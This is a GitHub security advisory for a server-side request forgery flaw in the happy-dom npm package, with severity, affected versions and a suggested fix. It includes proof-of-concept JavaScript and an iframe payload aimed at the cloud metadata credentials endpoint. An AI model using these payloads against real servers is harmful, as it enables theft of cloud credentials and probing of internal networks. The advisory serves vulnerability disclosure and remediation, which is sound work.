---
id: "ghsa-c8p4-j97h-3vg8"
title: "GHSA-c8p4-j97h-3vg8: Happy DOM: SSRF via iframe and link stylesheet when parsing untrusted HTML"
aliases:
  - "GHSA-c8p4-j97h-3vg8"
  - "CVE-2026-118660"
order: 79738971
ghsa:
  id: "GHSA-c8p4-j97h-3vg8"
  severity: "HIGH"
  published: "2026-10-28T21:06:42Z"
  modified: "2026-10-28T21:06:42Z"
  ecosystems:
    - "npm"
  packages:
    - "happy-dom"
  cwes:
    - "CWE-918"
---

# GHSA-c8p4-j97h-3vg8: Happy DOM: SSRF via iframe and link stylesheet when parsing untrusted HTML

| Field | Value |
| --- | --- |
| Advisory | GHSA-c8p4-j97h-3vg8 |
| Aliases | CVE-2026-118660 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N` |
| Weaknesses | [CWE-918](https://cwe.mitre.org/data/definitions/918.html) |
| Published | 2026-10-28T21:06:42Z |
| Modified | 2026-10-28T21:06:42Z |
| Reviewed by GitHub | 2026-10-28T21:06:42Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | happy-dom | introduced 0, fixed 21.0.0 | \<= 20.14.6 |

## Details

#### Summary
happy-dom v20.8.9 makes real server-side HTTP requests to arbitrary URLs when parsing HTML containing `<iframe>` or `<link rel="stylesheet">` elements. This behavior is enabled by default (`disableIframePageLoading: false`, `disableCSSFileLoading: false`). When an application uses happy-dom to parse untrusted HTML on the server side, an attacker can trigger Server-Side Request Forgery by embedding these elements.

#### Affected Versions
- happy-dom <= 20.8.9 (latest)

#### Vulnerable Behavior

By default, happy-dom has:
- `disableIframePageLoading: false` — iframes fetch their `src` URL via real HTTP requests
- `disableCSSFileLoading: false` — `<link>` stylesheets fetch their `href` URL via real HTTP requests

When untrusted HTML is parsed, these elements trigger real server-side HTTP requests to whatever URLs are specified. No special configuration or opt-in is needed.

#### Proof of Concept

##### Verified test (attacker server receives requests):
```javascript
const http = require('http');
const { Window } = require('happy-dom');

// Start attacker server
const srv = http.createServer((req, res) => {
    console.log(`SSRF HIT: ${req.method} ${req.url}`);
    res.writeHead(200, {'Content-Type': 'text/html'});
    res.end('<html><body>stolen</body></html>');
});

srv.listen(9995, () => {
    // iframe SSRF — happy-dom makes a real GET request
    const win1 = new Window({ url: 'http://localhost' });
    win1.document.write('<html><body><iframe src="http://127.0.0.1:9995/iframe-ssrf"></iframe></body></html>');

    // stylesheet SSRF — happy-dom makes a real GET request
    const win2 = new Window({ url: 'http://localhost' });
    win2.document.write('<html><head><link rel="stylesheet" href="http://127.0.0.1:9995/stylesheet-ssrf"></head><body></body></html>');
});
```

**Test output:**
```
SSRF HIT: GET /iframe-ssrf
SSRF HIT: GET /stylesheet-ssrf
```

Both requests confirmed received by the attacker server. Tested on happy-dom v20.8.9, Node.js v22.17.0, macOS.

##### Cloud metadata attack scenario:
```javascript
const { Window } = require('happy-dom');
const win = new Window({ url: 'http://localhost' });

// Attacker-controlled HTML triggers fetch to AWS metadata endpoint
win.document.write('<html><body><iframe src="http://169.254.169.254/latest/meta-data/iam/security-credentials/"></iframe></body></html>');
```

#### Impact
- **Cloud credential theft** — `<iframe src="http://169.254.169.254/...">` fetches AWS/GCP/Azure metadata
- **Internal network scanning** — probe internal services and ports
- **Data exfiltration** — read responses from internal APIs
- **Affects any server-side use case** — web scraping, email HTML rendering, SSR, testing with external HTML input

#### Suggested Fix
Change defaults to disable external resource loading:
```javascript
disableIframePageLoading: true,  // change from false
disableCSSFileLoading: true,     // change from false
```

Or add URL validation to block private IP ranges and cloud metadata endpoints before fetching.

## References

- WEB: <https://github.com/capricorn86/happy-dom/security/advisories/GHSA-c8p4-j97h-3vg8>
- WEB: <https://github.com/capricorn86/happy-dom/pull/2502>
- WEB: <https://github.com/capricorn86/happy-dom/commit/0a99c7525a1d0043e3182843ae33466ab7b19e74>
- PACKAGE: <https://github.com/capricorn86/happy-dom>
- WEB: <https://github.com/capricorn86/happy-dom/releases/tag/v21.0.0>
